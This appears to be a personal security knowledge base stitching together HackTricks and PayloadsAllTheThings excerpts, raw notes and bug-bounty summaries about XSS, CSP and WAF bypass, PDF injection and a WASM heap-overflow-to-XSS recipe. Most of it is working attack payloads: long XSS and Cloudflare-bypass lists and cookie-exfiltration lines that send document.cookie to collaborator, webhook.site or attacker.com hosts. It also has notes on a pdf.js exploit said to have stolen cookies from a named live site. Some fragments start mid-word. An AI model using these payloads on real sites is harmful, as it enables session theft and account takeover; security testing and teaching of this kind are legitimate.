4. Verify timing and impact separately: the injected node must exist before the read, and CSP, Trusted Types, URL validation, or later normalization may still stop the final sink.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Interaction-aware hunting

**Target:** N/A (reference: HACKTRICKS)

A passive page load only covers initialization code. Sinks are frequently hidden behind event handlers or branches that require an unadvertised query key/value or fragment. The SWIPE research combined UI-action fuzzing with dynamic symbolic execution (DSE): interaction fuzzing found 15% more confirmed vulnerable flows than passive analysis, and DSE synthesized URL parameters and fragments that exercised paths missed by ordinary parameter wordlists.

Use the same idea during manual testing:

1. Seed a distinct canary into `location.search`, `location.hash`, path segments, `document.referrer`, `window.name`, web messages, and storage. Change **parameter names as well as values**.
2. Keep sink hooks/DOM Invader running while exercising clicks, typing, paste, focus/blur, form submission, scrolling, resizing, drag/drop, and history navigation. Repeat actions after asynchronous components and lazy-loaded routes render.
3. Search source maps and bundles for `URLSearchParams.has/get`, `location.search/hash`, router helpers, `switch` statements, and regex/string comparisons. These reveal the constraints a URL must satisfy before the vulnerable branch becomes reachable.
4. Preserve the exact state and action sequence that reaches the sink. Re-test with the final payload because a canary flow is not proof that the parser context is executable.

The published [SWIPE artifact](https://doi.org/10.5281/zenodo.15883603) can reproduce this strategy with a taint-enabled Chromium. After extracting it, the paper's minimal Docker workflow is:

```bash
docker build -t swipe:latest .
docker run --rm -it -p 5550:5550 --entrypoint=bash swipe
cd jalangi2-workspace/scripts/swipe/
# In config/config.json enable "run-ui-fuzzer" and/or "try-alternative-paths"
./run.sh
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## New (2023-2025) CSP bypass techniques with iframes

**Target:** N/A (reference: HACKTRICKS)

mit credentials to an external domain, even when `script-src 'none'` is present. Always complement `default-src` with `form-action`!

**Defensive notes (quick checklist)**

1. Always send *all* CSP directives that control secondary contexts (`form-action`, `frame-src`, `child-src`, `object-src`, etc.).
2. Do not rely on nonces being secret—use `strict-dynamic` **and** eliminate injection points.
3. When you must embed untrusted documents use `sandbox="allow-scripts allow-same-origin"` **very carefully** (or without `allow-same-origin` if you only need script execution isolation).
4. Consider a defense-in-depth COOP+COEP deployment; the new `<iframe credentialless>` attribute (§ below) lets you do so without breaking third-party embeds.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Why integer math still matters on the web

**Target:** N/A (reference: HACKTRICKS)

Even though much business logic in modern stacks is written in *memory-safe* languages, runtimes, native extensions, parsers, databases, and FFI boundaries still impose fixed-width integer representations. Whenever user-controlled numbers allocate buffers, compute offsets, or participate in length checks, **wraparound, truncation, or precision loss can transform an apparently harmless parameter into an out-of-bounds access, logic bypass, or denial of service**.

Typical attack surface:

1. **Numeric request parameters** – classic `id`, `offset`, or `count` fields.
2. **Length / size headers** – `Content-Length`, WebSocket frame length, HTTP/2 `continuation_len`, etc.
3. **File-format metadata parsed server-side or client-side** – image dimensions, chunk sizes, font tables.
4. **Language-level conversions** – signed↔unsigned casts in PHP/Go/Rust FFI, JS `Number` → `int32` truncations inside V8.
5. **Authentication & business logic** – coupon value, price, or balance calculations that silently overflow.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Browser renderer exploitation chain

**Target:** N/A (reference: HACKTRICKS)

1. An **integer overflow** in a browser renderer or JavaScript engine produces memory corruption.
2. A successful exploit turns that corruption into renderer-process code execution or another powerful primitive.
3. A separate sandbox escape is normally required for operating-system compromise.

This native RCE path is distinct from XSS. Integer truncation can also lead directly to DOM XSS when it bypasses application validation, as in the next section, but native renderer compromise does not need to “become stored XSS.”
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Defensive guidelines

**Target:** N/A (reference: HACKTRICKS)

1. **Use checked arithmetic**, not merely wider types – for example Rust `checked_add`/`checked_mul`, Java `Math.multiplyExact`, compiler overflow builtins, or explicit precondition checks. In Go, `sum, carry := bits.Add64(x, y, 0)` exposes unsigned overflow through a nonzero `carry`, which the caller must reject rather than ignoring.
2. **Validate ranges early**: reject any value outside business domain before arithmetic.
3. **Enable relevant compiler sanitizers**: Clang's `-fsanitize=integer` or targeted signed/unsigned-overflow checks and UBSan during testing. Go's race detector finds data races, not integer overflow.
4. **Adopt fuzzing in CI/CD** – combine coverage feedback with boundary corpora.
5. **Stay patched** – browser integer overflow bugs are frequently weaponised within weeks.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Basic Information

**Target:** N/A (reference: HACKTRICKS)

**Hoisting** is a common shorthand for the observable behavior by which JavaScript bindings are created during scope instantiation before evaluation reaches their declaration. The source text is not literally moved, and the behavior differs for function declarations, `var`, lexical declarations (`let`, `const`, and `class`), and static imports.

The engine parses a script or module before evaluating it and creates its bindings as part of declaration instantiation. A syntax error prevents evaluation entirely; hoisting gadgets instead help with **runtime** failures such as an otherwise undeclared identifier.

It is crucial to understand that:

1. The script must be free of syntax errors for execution to occur. Syntax rules must be strictly adhered to.
2. The placement of code within the script affects execution due to hoisting, although the executed code might differ from its textual representation.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Types of Hoisting

**Target:** N/A (reference: HACKTRICKS)

Based on the information from MDN, there are four distinct types of hoisting in JavaScript:

1. **Value Hoisting**: Enables the use of a variable's value within its scope before its declaration line.
2. **Declaration Hoisting**: Allows referencing a variable within its scope before its declaration without causing a `ReferenceError`, but the variable's value will be `undefined`.
3. This type alters the behavior within its scope due to the variable's declaration before its actual declaration line.
4. The declaration's side effects occur before the rest of the code containing it is evaluated.

In detail, function declarations exhibit type 1 hoisting behavior. The `var` keyword demonstrates type 2 behavior. Lexical declarations, which include `let`, `const`, and `class`, show type 3 behavior. Lastly, `import` statements are unique in that they are hoisted with both type 1 and type 4 behaviors.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Brief Defensive Notes

**Target:** N/A (reference: HACKTRICKS)

From the attacker side, the fixes to look for are predictable:

1. Escaping `\`, `(` and `)` before placing user input inside PDF strings.
2. Using **hex strings** (`<...>`) instead of raw `( ... )` strings for untrusted data.
3. Stripping `/OpenAction`, `/AA`, `/Launch`, `/SubmitForm`, and document-level `/JavaScript` names when sanitizing PDFs.
4. Updating vulnerable viewers/libraries such as **PDF.js** and **jsPDF**.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Know Your Viewer First

**Target:** N/A (reference: HACKTRICKS)

A useful nuance when testing browser-based viewers:

- Seeing `app.alert(1)` only proves that the viewer executes some **embedded PDF JavaScript / actions**.
- It **doesn't automatically mean arbitrary DOM JavaScript execution** in the surrounding web origin.
- In **PDF.js**, the dangerous 2024 bug was not regular `/JS`, but **FontMatrix-controlled code generation** inside the glyph renderer.
- In **commercial browser SDKs**, the interesting bugs are often in their **Acrobat-JS emulation layer**, `eval`-based sandboxes, or unsafe bridging into the hosting page / Electron container.

So during triage, distinguish between:

1. **PDF feature support** (`app.alert`, `submitForm`, `/OpenAction`, `/AA`)
2. **PDF object injection** (breaking out of a reflected string / dictionary)
3. **Viewer vulnerability** (e.g. PDF.js `FontMatrix` injection)
4. **Origin escalation** (turning PDF JS into a real XSS / Electron RCE primitive)
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## TL;DR – Modern Attack Workflow (2024-2026)

**Target:** N/A (reference: HACKTRICKS)

1. Find any user-controlled value that lands inside a **PDF string** like `( ... )`, a `/URI ( ... )`, a `/JS ( ... )`, or a field / annotation dictionary.
2. Inject `)` (or another structure-breaking sequence) to close the original value, append your own **action dictionary** or **new object**, and reopen the original syntax if needed.
3. Deliver the malicious PDF to a victim, an internal reviewer, or a backend workflow that opens / previews PDFs.
4. Pivot depending on the viewer:
   - **Acrobat / Reader** → richest JavaScript API surface (`submitForm`, `getPageNthWord`, form actions, etc.)
   - **Chrome / Edge PDFium** → more limited, but still interesting for annotation / widget tricks and blind callbacks
   - **Firefox / PDF.js** → classic `/JS (app.alert(1))` support is not equivalent to arbitrary JS; for real code exec think about **viewer bugs** such as **CVE-2024-4367**

Example (annotation link hijack):
```pdf
(https://victim.internal/) ) /A << /S /JavaScript /JS (app.alert("PDF pwned")) >> /Next (
```
The first `)` closes the original URI string, then a new **Action** dictionary is injected.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## WebAssembly linear memory corruption to DOM XSS (template overwrite)

**Target:** N/A (reference: HACKTRICKS)

This technique shows how a memory-corruption bug inside a WebAssembly (WASM) module compiled with Emscripten can be weaponized into a reliable DOM XSS even when input is sanitized. The pivot is to corrupt writable constants in WASM linear memory (e.g., HTML format templates) instead of attacking the sanitized source string.

Key idea: In the WebAssembly model, code lives in non-writable executable pages, but the module’s data (heap/stack/globals/"constants") live in a single flat linear memory (pages of 64KB) that is writable by the module. If buggy C/C++ code writes out-of-bounds, you can overwrite adjacent objects and even constant strings embedded in linear memory. When such a constant is later used to build HTML for insertion via a DOM sink, you can turn sanitized input into executable JavaScript.

Threat model and preconditions
- Web app uses Emscripten glue (Module.cwrap) to call into a WASM module.
- Application state lives in WASM linear memory (e.g., C structs with pointers/lengths to user buffers).
- Input sanitizer encodes metacharacters before storage, but later rendering builds HTML using a format string stored in WASM linear memory.
- There is a linear-memory corruption primitive (e.g., heap overflow, UAF, or unchecked memcpy).

Minimal vulnerable data model (example)
```c
typedef struct msg {
    char *msg_data;       // pointer to message bytes
    size_t msg_data_len;  // length after sanitization
    int msg_time;         // timestamp
    int msg_status;       // flags
} msg;

typedef struct stuff {
    msg *mess;            // dynamic array of msg
    size_t size;          // used
    size_t capacity;      // allocated
} stuff; // global chat state in linear memory
```

Vulnerable logic pattern
- addMsg(): allocates a new buffer sized to the sanitized input and appends a msg to s.mess, doubling capacity with realloc when needed.
- editMsg(): re-sanitizes and memcpy’s the new bytes into the existing buffer without ensuring the new length ≤ old allocation → intra‑linear‑memory heap overflow.
- populateMsgHTML(): formats sanitized text with a baked stub like "<article>%.*s</article>" residing in linear memory. The returned HTML lands in a DOM sink (e.g., innerHTML).

Allocator grooming with realloc()
```c
int add_msg_to_stuff(stuff *s, msg new_msg) {
    if (s->size >= s->capacity) {
        s->capacity *= 2;
        s->mess = (msg *)realloc(s->mess, s->capacity * sizeof(msg));
        if (s->mess == NULL) exit(1);
    }
    s->mess[s->size++] = new_msg;
    return s->size - 1;
}
```
- Send enough messages to exceed the initial capacity. After growth, realloc() often places s->mess immediately after the last user buffer in linear memory.
- Overflow the last message via editMsg() to clobber fields inside s->mess (e.g., overwrite msg_data pointers) → arbitrary pointer rewrite within linear memory for data later rendered.

Exploit pivot: overwrite the HTML template (sink) instead of the sanitized source
- Sanitization protects input, not sinks. Find the format stub used by populateMsgHTML(), e.g.:
  - "<article>%.*s</article>" → change to "<img src=1      onerror=%.*s>"
- Locate the stub deterministically by scanning linear memory; it is a plain byte string within Module.HEAPU8.
- After you overwrite the stub, sanitized message content becomes the JavaScript handler for onerror, so adding a new message with text like alert(1337) yields <img src=1 onerror=alert(1337)> and executes immediately in the DOM.

Chrome DevTools workflow (Emscripten glue)
- Break on the first Module.cwrap call in the JS glue and step into the wasm call site to capture pointer arguments (numeric offsets into linear memory).
- Use typed views like Module.HEAPU8 to read/write WASM memory from the console.
- Helper snippets:
```javascript
function writeBytes(ptr, byteArray){
  if(!Array.isArray(byteArray)) throw new Error("byteArray must be an array of numbers");
  for(let i=0;i<byteArray.length;i++){
    const byte = byteArray[i];
    if(typeof byte!=="number"||byte<0||byte>255) throw new Error(`Invalid byte at index ${i}: ${byte}`);
    HEAPU8[ptr+i]=byte;
  }
}
function readBytes(ptr,len){ return Array.from(HEAPU8.subarray(ptr,ptr+len)); }
function readBytesAsChars(ptr,len){
  const bytes=HEAPU8.subarray(ptr,ptr+len);
  return Array.from(bytes).map(b=>(b>=32&&b<=126)?String.fromCharCode(b):'.').join('');
}
function searchWasmMemory(str){
  const mem=Module.HEAPU8, pat=new TextEncoder().encode(str);
  for(let i=0;i<mem.length-pat.length;i++){
    let ok=true; for(let j=0;j<pat.length;j++){ if(mem[i+j]!==pat[j]){ ok=false; break; } }
    if(ok) console.log(`Found "${str}" at memory address:`, i);
  }
  console.log(`"${str}" not found in memory`);
  return -1;
}
const a = bytes => bytes.reduce((acc, b, i) => acc + (b << (8*i)), 0); // little-endian bytes -> int
```

End-to-end exploitation recipe
1) Groom: add N small messages to trigger realloc(). Ensure s->mess is adjacent to a user buffer.
2) Overflow: call editMsg() on the last message with a longer payload to overwrite an entry in s->mess, setting msg_data of message 0 to point at (stub_addr + 1). The +1 skips the leading '<' to keep tag alignment intact during the next edit.
3) Template rewrite: edit message 0 so its bytes overwrite the template with: "img src=1      onerror=%.*s ".
4) Trigger XSS: add a new message whose sanitized content is JavaScript, e.g., alert(1337). Rendering emits <img src=1 onerror=alert(1337)> and executes.

Example action list to serialize and place in ?s= (Base64-encode with btoa before use)
```json
[
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},
  {"action":"add","content":"hi","time":1756840476392},

…
Root cause: N/A (reference technique, no target context)
```

> Source: HackTricks

---

## Pdf js cve 2024 4367 fontmatrix string injection into compil 1792558380

**Target:** N/A (reference: LEARNED)

pdf.js <4.2.67 dumps each glyph path op as a source line into `compiledGlyphs[char] = new Function('c','size', body)`.
body = ops.map(op => 'c.'+op.cmd+'('+op.args.join(',')+');\n'). The transform op's args ARE the FontMatrix array — and its last element can be a PDF STRING, joined verbatim into the generated code: e.g. /FontMatrix [0.9 0 0 0.9 0 (1\);ATTACKER-JS\n//)]. Compiled body becomes:
    c.save();
    c.transform(0.9,0,0,0.9,0,1);ATTACKER-JS
    //);
    c.scale(size,-size); c.restore();  — payload (or //): argument-join injection; the \( \) escapes decode to parens at PDF string parse level.
RUNTIME GATES (old bundles/discoverable in any 1.x build, all decoded off live bundle):
1) paintChar only builds/invokes the compiled path when font.disableFontFace OR textRenderingMode & ADD_TO_PATH_FLAG (=4). So content stream must include '4 Tr' (FILL_ADD_TO_PATH). Modes 5-7 also carry the flag.
2) paintChar then does not immediately call the fn when only the ADD flag is set: it pushes {addToPath: compiledFn} onto pendingTextPaths; endText() later runs t.save(); ... a.addToPath(t, fontSize) — the invocation point that executes our code.
3) Producer side (worker/evaluator): FontPath commonobjs are only sent when i.data && (textRenderMode&4) — i.data = embedded font stream bytes. A tiny stub stream suffices as long as it is truthy.
4) FONT MATRIX PRECEDENCE: with a real parseable CFF embedded, the CFF top-dict FontMatrix (e.g. 0.001) is used for the transform op and the dict /FontMatrix injection does NOT fire. The vector requires an embedded stream that fails/skips CFF matrix lookup (stub bytes) so the pdf.js font-dict matrix (str) wins.
5) MULTI-GLYPH RACE: multi-char strings trigger a second getPathGenerator lookup that may hit 'Requesting object that isn't resolved yet g_d0_f1_path_b' and abort the showText loop BEFORE endText -> execution never happens. Use single-glyph text: '(A) Tj'.
6) Timing race: the async stub CFF parse error ('255 is not a valid DICT command') can still abort the pipeline for bigger payloads — shorter payloads (title-set, cookie exfil) execute reliably.
Verified end to end on Hubstaff Talent pdf.js 1.3.91 (2026-10-21): benign title payload executed; cookie exfil payload via location landed in collector with victim ajs_user_id. Per-program findings entry: selfhosted/hubstaff/findings/P2-001.
Root cause: N/A (reference technique, no target context)

---

## <!-- This is a comment and won't be shown or executed on the website>

**Target:** N/A (reference: NOTES)

t > open image in a new tab > it should execute XSS

also if you find this file: https://example.com/swagger-ui   >>  google swagger ui XSS

not necessarily swagger-ui > explore other options as well.

XSS exploit:-

how black hat hackers exploit xss
1. open a server (like from burp collaborator or VPS server, etc.)
2. q7ysru82v43wpf4ugsoi3m702r8iw8kx.oastify.com		#serverlink from burp for example

payload:- >> this can be used anywhere with input
<script>
fetch('https://SERVERLINK',{		
method: 'POST'
mode: 'no-cors'
body: document.cookie
});
</script>

-> DOM-based vulnerabilities arise when a website contains JavaScript that takes an attacker-controllable value, known as a source, and passes it into a dangerous function, known as a sink.

Input Vectors:
- Customizable Themes & Profiles via CSS
- Event or meeting names
- URI based
- Imported from a 3rd party (think Facebook integration)
- JSON POST Values (check returning content type)
- File Upload names
- Uploaded files (swf, HTML, ++)
- Custom Error pages
- fake params - ?realparam=1&foo=bar’+alert(/XSS/)+’
- Login and Forgot password forms

Common Params:
onload, allowedDomain, movieplayer, xmlPath, eventhandler, callback (more on OWASP page)

XSS can be found in:-
parameters
inputs
contact us pages
headers
inside images, pdf and files
cookies
paths and directories
Root cause: N/A (reference technique, no target context)

---

## Xss

**Target:** N/A (reference: NOTES)

%PDF-1.7
 1. 0 obj
 <</Pages 1 0 R /OpenAction 2 0 R>>
 2 0 obj
 <</S /JavaScript /JS (app.alert(1))
 >> trailer <</Root 1 0 R>>

## Valid Email
test+(<script>alert(0)</script>@example.com
"<img/src/onerror=alert(0)"@xss.com
["');alert('XSS');//"]@xss.com
test@gmail.com%27\%22%3E%3Csvg/onload=alert(/xss/)%3E

"><img src=x onerror=alert(document.domain)>
<img src/onerror=prompt(document.cookie)>
<iframe src="javascript:alert(document.cookie)"></iframe>

<svg onload=prompt(document.cookie);>
%3Csvg%2Fonload%3Dprompt%28document.cookie%29%3B%3E
%253Csvg%252Fonload%253Dprompt%2528document.cookie%2529%253B%253E
1. /index.php?a=search&keyword=
2. /index.php?a=downloads&b=search&desc=1&keyword=
3. /index.php?a=downloads&b=search&keyword=
4. /index.php?a=shop&b=search&keyword=
5. /index.php?a=downloads&b=search&in=&keyword=

'">hossamshady
"><svg/onload=confirm(document.cookie)>"@x.y
	hossam@gmail.com'\"><svg/onload=confirm(1)>
	"><img src="https://www.no-gods-no-masters.com/images_designs/anonymous-gandhi-d001001207265.png" />@x.y

javascript protocol
javascript://%0aalert()
javascript:/**/%0aalert()
JavaScript:confirm()
JavaScript://%250alert(1)//?1
JavaScript://%250A1?alert(1):0
JavaScript://%E2%80%A9alert(1)//?1
/file.svg?url=https://brutelogic.com.br/poc.svg
javascript%3A%2F%2F%250Aalert%281%29 
javascript%3A%2561lert%281%29 javascript%3A%7B+alert%600%60+%7D
Root cause: N/A (reference technique, no target context)

---

## Xss

**Target:** N/A (reference: NOTES)

g onload=alert(1)+
<svg onload=alert(1)<!--

<opening_tag>PAYLOAD</closing_tag>

<svg onload=alert(1)%20
<svg onload=alert(1)%0A
<svg onload=alert(1)%0C
<svg onload=alert(1)%0D
<svg onload=alert(1)%09

<opening_tag>PAYLOAD</closing_tag>

Bug : RXss 
Payload : "'`><\x00img src=xxx:x onerror=javascript:alert(1)>

Final payload:
<svg><animate onend=a\u006cert(1) dur=1s>

The final payload :
<a class="w-100" href=javascript:alert(document.cookie) // target=_self target="_blank">

Paylaod - \">'>\"><img/src/onerror=confirm(document.cookie)>

Cross mark "'><H1 on*>1
White heavy check mark "'><H1>1

Mi payload final fué:

">

<input/onfocus=prompt(document.domain) autofocus>

Some payloads that worked for me in popping up a stored XSS:-

1. <img src=`xx:xx`onerror=alert(1)>
2.  style="x:">
3. \";alert('XSS');//
4. "autofocus/onfocus=alert(1)//
5. '-alert(1)-'

https://github.com/danielmiessler/SecLists/blob/master/Fuzzing/XSS/XSS-OFJAAAH.txt

“><<img onerror=alert(document.cookie) src>

Cloudflare XSS WAF Bypass:
Cloudflare XSS WAF Bypass

<svg onx=() onload=(confirm)(1)>

New CloudFlare XSS Bypass! 
<svg onload=alert%26%230000000040"1")>

<svg onx=() onload=window.alert?.()>

XSS payload to keep on your notes:

<script>alert(1)</script> -> nginx block

"><img src=x onerror=alert(1)> -> Wordfence block
Root cause: N/A (reference technique, no target context)

---

## Bypass onxxxx Blacklist

**Target:** N/A (reference: PATT)

1. Use less known tag
2. Bypass onxxx= filter with a null byte/vertical tab/Carriage Return/Line Feed
3. Bypass onxxx= filter with a '/'
Root cause: N/A (reference technique, no target context)

> Source: PayloadAllTheThings

---

## XSS — Reflected

**Target:** N/A (reference: personal security KB)

1. Find reflection points (search, error msgs, params, headers, cookies)
2. Determine context: HTML body, attribute, JS string, URL, href
3. Test basic probe and observe filtering/encoding
4. Craft context-appropriate payload (break out of current context)
5. Test for DOM sinks: document.write, innerHTML, location.href, eval()
6. Check JS files for sources and sinks using js_sinks pipeline
7. Escalate: cookie theft via fetch to collaborator, CSRF, keylogging
8. Try encoding variations: URL, double URL, HTML entities, unicode, octal, hex, base64
9. Try changing User-Agent to mobile — different rendering context

Root cause: N/A (reference technique, no target context)

---

## Methodology

**Target:** N/A (reference: personal KB)

1. Locate all reflected/stored/DOM inputs
2. Determine reflection context (raw HTML / attribute / JS / template literal)
3. Test if `<` is filtered — if not, inject tags; if yes, try attribute events
4. Try event handlers with encoding tricks if blacklist is in place
5. For blind XSS: inject OOB callbacks (`<script src=//attacker.com/x.js>`)
6. Escalate PoC to cookie theft / credential capture
7. Check `document.domain` to confirm origin scope

Root cause: N/A (reference technique, no target context)

---

## XSS with CSP Bypass via unpkg.com on a Large French E-commerce Help Subdomain

**Target:** Large French e-commerce site (aide.example.com, redacted)

**Severity/Bounty:** - (not rewarded)

1. On the help/search subdomain, inject simple HTML (<b>Bold text</b>) into the query parameter and see it rendered.
2. Read the CSP: script-src 'self' *.inbenta.* unpkg.com *.apple.com - note unpkg.com is allowlisted.
3. Find a script on unpkg.com that can be abused as a gadget (the csp-bypass project on GitHub) and reference it in the injected HTML.
4. Load https://aide.example.com/results?query=TEST"><script src="https://unpkg.com/<gadget>"></script> and confirm JS execution despite CSP.
Root cause: User input was reflected into HTML without encoding, and the CSP allowlisted a public CDN (unpkg.com) that hosts arbitrary user-publishable scripts, so the policy could be bypassed.

> Source: https://medium.com/@Itachi0xf/d%C3%A9couverte-dune-vuln%C3%A9rabilit%C3%A9-xss-avec-contournement-de-la-csp-via-unpkg-com-02437e0eac34

---

## Reflected XSS to Account Takeover on a Large Blog (Base64-Encoded Payload Bypass)

**Target:** Large blog platform (jp.redacted.com)

**Severity/Bounty:** - (report unanswered)

1. Enumerate subdomains and run param spider -d jp.redacted.com -s to list parameters.
2. The s= parameter reflects a simple <script>alert(1)</script> - reflected XSS confirmed.
3. Try to escalate with <img src=x onerror=document.location='https://webhook.site/<id>?c='+document.cookie>; it did not execute.
4. Base64-encode the payload and submit the encoded form - it executed and the victim's cookies arrived at the webhook.
Root cause: The s parameter reflected user input into the page without encoding, and the weak filter that blocked plain payloads was bypassed with Base64 encoding.

> Source: https://osintteam.blog/how-i-discovered-account-takeover-ato-via-cross-site-scripting-xss-34698ee54009

---

## Reflected XSS via a Hidden filelocation Endpoint in an Android App (VDP)

**Target:** VDP covering one domain plus Android/iOS apps (redacted.com)

**Severity/Bounty:** - (hall of fame)

1. Test the web app (token-protected, no findings) and fuzz for backups with Fuzzuli, DirtyWords and Feroxbuster.
2. Examine the Android app in Android Studio and find an endpoint that fetches files via ?filelocation=.
3. Replay the request with filelocation=evil.com - the app page redirects to the attacker domain (open redirect).
4. Replace the URL with javascript:prompt(document.domain); it executes - reflected XSS (use known bypasses when filtered).
Root cause: The filelocation parameter was passed into a navigation/redirect sink without scheme validation, so javascript: URIs executed in the app's webview.

> Source: https://cyb3rc4t.medium.com/hidden-reflected-xss-via-android-application-in-vdp-68f4210196f1

---

## Reflected XSS on a Global Car Manufacturer Website

**Target:** global car website

1. Map query parameters and path segments that reflect into the HTML response.
2. Send `"><script>alert(document.domain)</script>` and inspect the raw response (not the rendered DOM) for the reflection.
3. If filtered, try alternate contexts and encodings: attribute break-out, event handlers, `javascript:` URLs, double encoding.
4. Confirm execution in a real browser and demonstrate cookie access (`document.cookie`).
Root cause: A request parameter was reflected into the HTML page without output encoding, allowing script execution in the victim's browser context.

> Source: https://medium.com/@gg20205959/discovery-of-reflected-xss-vulnerability-on-a-global-car-website-2-ddfc7ba9f67d

---

## WAF Bypass via Alternate Payload Forms — Three Reflected XSS on One Domain

**Target:** target.com (bug bounty)

1. Use a parameter-hunting dork to find forgotten subdomains: `site:target.com inurl:= inurl:? inurl:&`.
2. On the discovered subdomain, test a simple reflected payload: `"><script>alert(1)</script>` — blocked with 403.
3. Recognise the filter is a blocklist, not a parser: try a tag/attribute form the list misses, e.g. `"><svg onload=alert(1)>`.
4. If still blocked, use an obfuscated payload: `jaVasCript:/*...*/`, comment-split keywords, `<svg/onload=...>`, mixed case.
5. Confirm execution and repeat the same technique on other parameters of the domain — three RXSS from one bypass.
Root cause: The WAF filtered a small payload blocklist but not the full HTML/JS grammar, so alternate encodings and tag/attribute forms bypassed it and reflected XSS executed.

> Source: https://osintteam.blog/alert-reflected-xss-detected-57850c34a61e

---

## Reflected XSS Escalated to Admin Account Takeover Behind HttpOnly/SameSite Cookies

**Target:** well-known API documentation platform

1. Find a GET `redirect` parameter that is partially sanitised — it reflects into a hidden form input.
2. The page body has an `onload` listener that auto-submits the form, so a normal payload never fires; escape the attribute with a quote instead.
3. Use a Chromium-only event that fires without interaction: `a" oncontentvisibilityautochange="alert(1)" style="content-visibility:auto`.
4. Cookies are HttpOnly + SameSite, so cookie theft is out — instead use the XSS to make authenticated requests as the admin (fetch admin endpoints with credentials) and exfiltrate the responses.
5. Escalate to admin account takeover by abusing an admin-only action from the injected page.
Root cause: The redirect parameter was only partially sanitised (attribute context escaped with a quote), letting an attacker inject an event handler; because the session cookie was HttpOnly, the impact was escalated through same-origin authenticated requests rather than cookie theft.

> Source: https://medium.com/@dhakatedeep909/escalating-rxss-with-httponly-samesite-session-cookies-a1ba3b9e50c1

---

## Reflected XSS in the Registration Form's first_name Field

**Target:** web application (bug bounty)

1. Register and intercept the registration request; the `first_name` value reflects into the page inside an input tag.
2. The filter blocks `<script>` but not event handlers.
3. Inject `"onmouseover=alert(document.cookie)` (or `"onerror=...`) into `first_name`.
4. Reload the page and move the mouse over the input to fire the handler.
5. Report the reflected XSS with the payload and the affected parameter.
Root cause: The first_name field was reflected into an HTML attribute without encoding or event-handler filtering, allowing attribute break-out and JavaScript execution.

> Source: https://medium.com/@ziadsakr/xss-in-registration-form-a-bug-bounty-success-6fb9450b0e66

---

## Reflected XSS Through a JSON POST Body Using Unicode Quotes and Comment-Split Keywords

**Target:** public Bugcrowd program

1. Find a POST endpoint that accepts a JSON object (cart/checkout-style: `title`, `price`, `quantity`, `subTotal`, `totalQuantity`, `loyaltyPoints`) and reflects values into the response page.
2. Send a marker into every field (`Rezk1><`, `Rezk2><`, ...) to find which ones reflect unencoded.
3. Inject `"><script>alert(1)</script>` — a WAF blocks the plain form.
4. Encode the quote as a Unicode escape (`\u0022`) and split the keyword with a comment: `\u0022><script>/**/alert(1)/**/</script>`.
5. The payload executes — the JSON parser decodes the escape after the WAF inspection.
Root cause: The WAF inspected the raw JSON text while the application decoded Unicode escapes before rendering, so an escaped quote plus comment-split keywords bypassed the filter and reflected XSS.

> Source: https://ak-rizk.medium.com/reflected-cross-site-scripting-xss-via-post-request-f0d54ee84f99

---

## Param Miner Finds a Hidden msg Parameter — Three XSS via Uncommon Tags

**Target:** login.php (bug bounty target)

1. Run Burp's Param Miner with "Guess everything" against `login.php` during application mapping.
2. It discovers an undocumented `msg` parameter that is reflected on the login page.
3. Standard payloads are filtered, so use an uncommon tag/event pair: `<details open id=ds\ ontoggle=alert(1)>` (backslash breaks the attribute name parsing).
4. Confirm execution on the login page.
5. Reuse the same parameter/tag on the other discovered endpoints — three XSS from one hidden parameter.
Root cause: An undocumented `msg` parameter was reflected without encoding, and the filter only covered common tags/events, so an uncommon `<details ontoggle>` payload executed.

> Source: https://medium.com/@0xbugatti/how-hidden-3xxss-got-revealed-b42f041d36f6

---

## Stored XSS in an ATS Resume Scanner via PDF Metadata Fields

**Target:** resume-scanning platform (ATS parser)

1. Use the resume-scanner feature: it accepts PDF uploads and renders the scan result in the browser.
2. Create a PDF and set its metadata fields (`name`, `description`, `author`) to an XSS payload: `<img src=x onerror=alert(document.cookie)>`.
3. Upload it and open the generated scan result link.
4. The payload executes in the browser of anyone viewing the scan — including recruiters/admins opening shared links.
5. Chain it to session-cookie theft/account hijack and report (the vendor fixed it silently without replying).
Root cause: The ATS parser copied PDF metadata fields into the rendered scan-result page without encoding, so a crafted PDF produced stored XSS that fired for anyone who opened the scan link.

> Source: https://medium.com/@0xw01f/they-ignored-my-bug-report-but-fixed-it-silently-my-experience-with-enhancv-a8ffe5e3e790

---

## Stored XSS in a Comment Box with a Simple img/onerror Payload

**Target:** blog/webpage with comment functionality

1. Find a page with a comment feature.
2. Submit `"><img src=x onerror=alert('xss')>` as the comment.
3. Reload the page — the payload is stored and executes on every visit.
4. Confirm persistence by opening the page in a different browser/session.
5. Report the stored XSS (session theft/defacement impact).
Root cause: Comment input was stored and rendered without sanitisation, so an img/onerror payload persisted and executed for every visitor of the page.

> Source: https://medium.com/@Zeroo_sec/how-i-found-my-first-xss-bug-553225548d29

---

## Reflected XSS in a utm Parameter with a Cloudflare-Bypassing Payload

**Target:** private HackerOne program

1. Collect URLs with your own recon tooling (waymore + katana) and find parameter-bearing pages.
2. Test a marker: `?utm=<test>` is reflected on the page.
3. Plain payloads are blocked by Cloudflare.
4. Use a Cloudflare-bypassing payload (attribute break-out with an encoded/obfuscated handler, e.g. `"><svg/onload=...>` variants circulating publicly) — it executes.
5. Report the RXSS with the exact URL and payload.
Root cause: The utm parameter was reflected into the page without encoding, and the Cloudflare ruleset only matched common payload signatures, so an obfuscated tag/event payload executed.

> Source: https://medium.com/@mohanad9837/here-is-how-i-got-my-first-bounty-78c18da7feeb

---

## NASA Stored XSS Bypassing a Client-Side Filter with a Unicode-Escaped alert()

**Target:** NASA subdomain

1. Find a page whose search queries are stored and re-rendered for other users.
2. Submit `<script>alert("Hello")</script>` — the client-side filter strips the special characters.
